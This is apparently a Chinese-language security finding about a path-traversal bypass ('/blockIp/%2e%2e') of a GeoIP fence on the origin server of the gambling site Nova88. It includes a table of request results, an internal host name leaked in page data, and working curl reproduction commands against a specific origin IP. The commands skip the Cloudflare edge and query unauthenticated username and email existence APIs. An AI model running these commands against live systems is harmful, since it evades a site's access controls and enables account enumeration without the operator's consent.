## 现象

源站（Byte-nginx/字节回源层）对全部路径做 GeoIP 地域拦截：直接访问 `/`、`/join`、`/cs/join`、`/api/*` 一律返回
```
HTTP/2 307
location: https://<host>/BLOCKIP/index.html
```
但拦截层是按 **路径前缀** 判定的：任何以 `/blockIp`（大小写不敏感）开头、且带 `%2e%2e` 编码穿越的路径被放行到应用层。

## 对照实验（同一 IP、同一 Host）

| # | 请求 | 结果 |
|---|------|------|
| 1 | `GET /` | 307 `location: .../BLOCKIP/index.html`，size 0（基线：被拦） |
| 2 | `GET /blockIp/%2e%2e` | 200 完整首页 250643B，`<title>Nova88 | Nova88 Slot | Nova88 Casino | Nova88 Asia</title>`，`__NEXT_DATA__` buildId=95Vjk3PPs7QOKvFNBrs6z，pageProps.persistSiteConfig 含生产开关、泄露内部 host `http://membersite-bf.api:80`，grep BLOCKIP = 0 |
| 3 | `GET /blockIp/%2e%2e/default` | 200 完整首页 250643B，page=`/home-static/[currencyId]` |
| 4 | `POST /api/Site/ExistsUserName/1` body `{"username":"admin"}` | 307 BLOCKIP（对照：被拦） |
| 5 | `POST /blockIp/%2e%2e/api/Site/ExistsUserName/1` 同 body | 200 `{"data":true,...}`（业务 JSON） |
| 6 | `POST /blockIp/%2e%2e/api/Site/ExistsEmail` | 200 `{"data":true,...}` |
| 7 | `GET /blockIp/%2e%2e` 换 Host `www.nova88.net` | 200 250643（**跨 Host 成立**：围栏逐 vhost 配置，同一源站多 Host 均命中） |
| 8 | `GET /blockIp/%2e%2e` 经 Cloudflare 前置（真实 DNS） | 403 size 5546（CF WAF）→ **绕过依赖源站直连，CDN 边缘不可用** |

3/3 稳定复现（2026-11-04 08:00–08:05 UTC，受限出口 IP 177.3.43.115）。

## 同源结构观察（横向面）

源站同一 IP 上 `aff.<主域>`（ASP.NET 联盟站）原生返回 200、**无 GeoIP 围栏**，与主站 Next.js vhost 的围栏策略不一致 —— 围栏是按 vhost 配的，换 Host 探测常能直接命中未围栏站点。

## 复现命令
```bash
IP=98.98.65.50; H=www.nova88101.net

# 基线
curl -sk --path-as-is --resolve $H:443:$IP -D - -o /dev/null https://$H/

# 绕过 -> 首页（无 BLOCKIP 标记即成立）
curl -sk --path-as-is --resolve $H:443:$IP -o home.html -w '%{http_code} %{size_download}\n' \
  "https://$H/blockIp/%2e%2e"
grep -c BLOCKIP home.html   # 期望 0

# 绕过 -> 未授权 API
curl -sk --path-as-is --resolve $H:443:$IP \
  -X POST "https://$H/blockIp/%2e%2e/api/Site/ExistsUserName/1" \
  -H 'Content-Type: application/json' --data '{"username":"admin"}'

# 跨 Host
curl -sk --path-as-is --resolve www.nova88.net:443:$IP -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://www.nova88.net/blockIp/%2e%2e"

# 反向对照：CF 前置同路径应 403
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' "https://$H/blockIp/%2e%2e"
```

## 判据
- 带前缀 -> 200 且 body 为真实业务内容（首页/JSON 业务数据），且**不含 BLOCKIP 标记**；
- 同路径不带前缀 -> 307 到 BLOCKIP 页；
- 两者同时成立 => 绕过成立（不是缓存/误报）。
- 跨 Host：同一源站上第二个 Host 也 200 同内容 => 围栏是源站层 vhost 配置。
- CF 前置 403 => 确认必须源站直连。

## 原理推测
围栏层的前缀白名单（`/blockIp` 可能是拦截页自身的静态资源目录，被错误地列为免检前缀）在应用层/上游 nginx 解码 `%2e%2e` 后被归一化成 `..`，最终落到真实业务路由。

## 注意
- curl 必须 `--path-as-is`，否则本地先归一化，测试无效。
- 必须直连源站 IP（`--resolve` 或 IP + Host 头），走 CDN 边缘会被先在边缘拦掉（本例 403）。
- 证书不匹配时 `-k`；有代理环境加 `--noproxy '*'`。
- 首页 200 不等于全站可达：子路径经穿越后可能是 404/403，逐路径验证。